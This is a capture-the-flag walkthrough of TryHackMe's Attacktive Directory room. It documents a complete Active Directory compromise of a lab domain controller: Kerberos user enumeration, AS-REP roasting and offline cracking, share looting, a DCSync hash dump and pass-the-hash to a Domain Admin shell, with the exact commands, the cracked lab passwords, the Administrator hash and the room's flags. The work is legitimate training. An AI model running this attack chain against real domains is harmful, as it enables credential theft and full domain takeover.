# TryHackMe: Attacktive Directory — Walkthrough

I'm documenting my full run through TryHackMe's **Attacktive Directory** room to lock in what I learned about attacking a real Active Directory environment — from the very first port scan all the way to a Domain Admin shell. All commands, output, and flags below are from my own attack against the room.

**Target:** `10.49.136.198` — Domain: `spookysec.local` (NetBIOS: `THM-AD`)

Before starting, make sure you have the following ready on your attack box:

- `kerbrute` — [grab the release binary here](https://github.com/ropnop/kerbrute/releases)
- `impacket` (`pip3 install impacket` or clone from [SecureAuthCorp/impacket](https://github.com/fortra/impacket))
- `enum4linux`, `smbclient`, `john`, `evil-winrm` — all included by default on Kali
- Your THM VPN config: `sudo openvpn <yourname>.ovpn`, then deploy the machine

Let's get into it.

---

### *Step 1: Port Scanning & Service Enumeration*

Every AD box starts the same way — figure out what's actually running before touching anything else.

```bash
sudo nmap -A 10.49.136.198
```

![nmap scan](images/01-nmap-scan.jpeg)

This single scan tells us almost everything we need to plan the rest of the attack. Ports 88 (Kerberos), 389 (LDAP), 445 (SMB), and 5985 (WinRM) are all open, and the RDP certificate/NTLM info leaks the domain name outright: **`spookysec.local`**, NetBIOS domain **`THM-AD`**, DC hostname **`AttacktiveDirectory`**. That confirms we're looking at a live Domain Controller, and it tells us exactly which tools to bring out next.

---

### *Step 2: SMB Enumeration with enum4linux*

With 139/445 open, `enum4linux` is the natural next move — it can pull the domain SID and RID-cycle through it anonymously to reveal built-in accounts and groups without any credentials at all.

```bash
enum4linux -a spookysec.local
```

![enum4linux output](images/03-enum4linux-rid-cycling.jpeg)

The output enumerates the domain SID (`S-1-5-21-3591857110-2884097990-301047963`) and walks it to reveal the full built-in group/account structure: `Administrator`, `krbtgt`, `Domain Admins`, `Domain Controllers`, `Enterprise Admins`, and more. It's a good structural map of the domain, but it won't surface *custom* usernames — for that we need Kerberos itself.

---

### *Step 3: Username Enumeration with Kerbrute*

Kerberos can be abused to confirm whether a username exists on the domain before any password is ever checked, which makes it a clean way to enumerate real accounts. Using a pre-built THM userlist:

```bash
kerbrute userenum -d spookysec.local --dc 10.49.136.198 userlist.txt
```

![kerbrute userenum output](images/02-kerbrute-userenum.jpeg)

Out of 73,317 candidate names tested, Kerbrute confirms **16 valid usernames**, including `james`, `robin`, `darkstar`, `paradox`, `ori`, `administrator` — and, most importantly, `svc-admin` and `backup`. Service accounts like these are usually the weak link in AD, so they're the next target.

---

### *Step 4: AS-REP Roasting*

Now that we have real usernames, we can check each one for the **"Does not require pre-authentication"** flag. If it's set, anyone can request that account's Kerberos AS-REP ticket with zero credentials — and part of that reply is encrypted with a key derived straight from the account's password, making it crackable offline. Impacket's `GetNPUsers.py` handles this:

```bash
impacket-GetNPUsers spookysec.local/ -usersfile ValidUsernames.txt -dc-ip 10.49.136.198 -no-pass
```

![GetNPUsers and John cracking](images/04-asreproast-getnpusers-john.jpeg)

Every account in the list comes back "doesn't have UF_DONT_REQUIRE_PREAUTH set" — except **`svc-admin`**, which hands back a full `$krb5asrep$23$...` hash. That hash is saved to a file and cracked offline with John:

```bash
john spookyhash.txt --wordlist=passwordlist.txt
john --show spookyhash.txt
```

```
$krb5asrep$23$svc-admin@spookysec.local@SPOOKYSEC.LOCAL:management2005
```

And just like that, **`svc-admin`'s** password turns out to be `management2005`.

---

### *Step 5: SMB Share Enumeration*

With a working set of credentials, it's time to see what `svc-admin` can actually reach on the file shares.

```bash
smbclient -L 10.49.136.198 -U svc-admin
```

Listing shares turns up something that isn't part of the Windows default set: a share simply called **`backup`**. Connecting to it:

```bash
smbclient \\\\10.49.136.198\\backup -U svc-admin
```

![smbclient share listing and file retrieval](images/05-smbclient-backup-share.jpeg)

Inside sits a single file, `backup_credentials.txt`. Pulling it down and printing it shows what's clearly an encoded string — the padding and character set are a dead giveaway for **Base64**.

---

### *Step 6: Decoding the Backup Credentials*

Rather than decode it blind, the string gets dropped straight into CyberChef's **From Base64** recipe:

![CyberChef decode](images/06-cyberchef-decode.jpeg)

```
backup@spookysec.local:backup2517860
```

A full, working credential pair for an account literally named `backup`. On a Domain Controller, an account with that name is very often granted **directory replication rights** — the permission a real backup solution would need to sync AD data, including password hashes.

---

### *Step 7: Dumping Domain Hashes (DCSync)*

If `backup` really does hold replication rights, we can abuse them directly with Impacket's `secretsdump.py` to pull every hash in the domain straight out of `NTDS.dit` — no code execution on the DC required.

```bash
impacket-secretsdump spookysec.local/backup:backup2517860@10.49.136.198
```

![secretsdump DCSync dump](images/07-secretsdump-dcsync.jpeg)

The first internal attempt (`RemoteOperations`) fails with `rpc_s_access_denied` — expected, since `backup` isn't a local admin. Impacket automatically retries with the **DRSUAPI** method instead, and this time it works, dumping the entire domain's NTLM hashes and Kerberos keys, including:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
krbtgt:502:...
spookysec.local\svc-admin:1114:...
spookysec.local\backup:1118:...
```

Interestingly, this dump also reveals a few accounts (`Muirland`, `Horshark`, `a-spooks`) that never showed up in the Kerbrute or enum4linux enumeration — DCSync pulls straight from the source, so it doesn't miss anything. Most importantly, we now have the **Administrator's NTLM hash**, and NTLM hashes don't need to be cracked to be useful.

---

### *Step 8: Administrator Access via Pass-the-Hash*

Nmap confirmed WinRM (5985) was open back in Step 1, and `evil-winrm` can authenticate directly with an NTLM hash — no plaintext password required.

```bash
evil-winrm -i 10.49.136.198 -u Administrator -H 0e0363213e37b94221497260b0bcb4fc
```

![evil-winrm administrator shell](images/08-evilwinrm-shell.jpeg)

```
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
thm-ad\administrator
```

That's Domain Admin, confirmed — full control of the Domain Controller, reached without ever cracking the Administrator's actual password.

---

### *Step 9: Capturing the Flags*

From here it's just a matter of walking each compromised account's desktop to collect the flags:

![flag capture](images/09-flag-capture.jpeg)

```
(Administrator) -> TryHackMe{ActiveDirectoryM4st3r}
(svc-admin)     -> TryHackMe{K3rb3r0s_Pr3_4uth}
(backup)        -> TryHackMe{B4ckM3UpScOtty!}
```

All flags captured — room complete!

---

## Attack Chain Recap

```
Nmap  →  enum4linux  →  Kerbrute  →  AS-REP Roast + John (svc-admin)
   →  smbclient (backup share)  →  CyberChef decode (backup account)
   →  secretsdump / DCSync (domain hashes)  →  evil-winrm Pass-the-Hash
   →  Administrator
```

One weak service-account password, reachable purely through pre-authentication abuse, was the entire way in. Everything after that — the SMB share, the DCSync rights, the Administrator hash — followed from that single crack.

## Repository Structure

```
.
├── README.md
└── images/
    ├── 01-nmap-scan.jpeg
    ├── 02-kerbrute-userenum.jpeg
    ├── 03-enum4linux-rid-cycling.jpeg
    ├── 04-asreproast-getnpusers-john.jpeg
    ├── 05-smbclient-backup-share.jpeg
    ├── 06-cyberchef-decode.jpeg
    ├── 07-secretsdump-dcsync.jpeg
    ├── 08-evilwinrm-shell.jpeg
    └── 09-flag-capture.jpeg
```

---

*Done as part of TryHackMe's "Attacktive Directory" room, in an authorized, isolated training environment. For educational use only — don't run these techniques against anything you don't own or have explicit permission to test.*

Thanks for reading :)
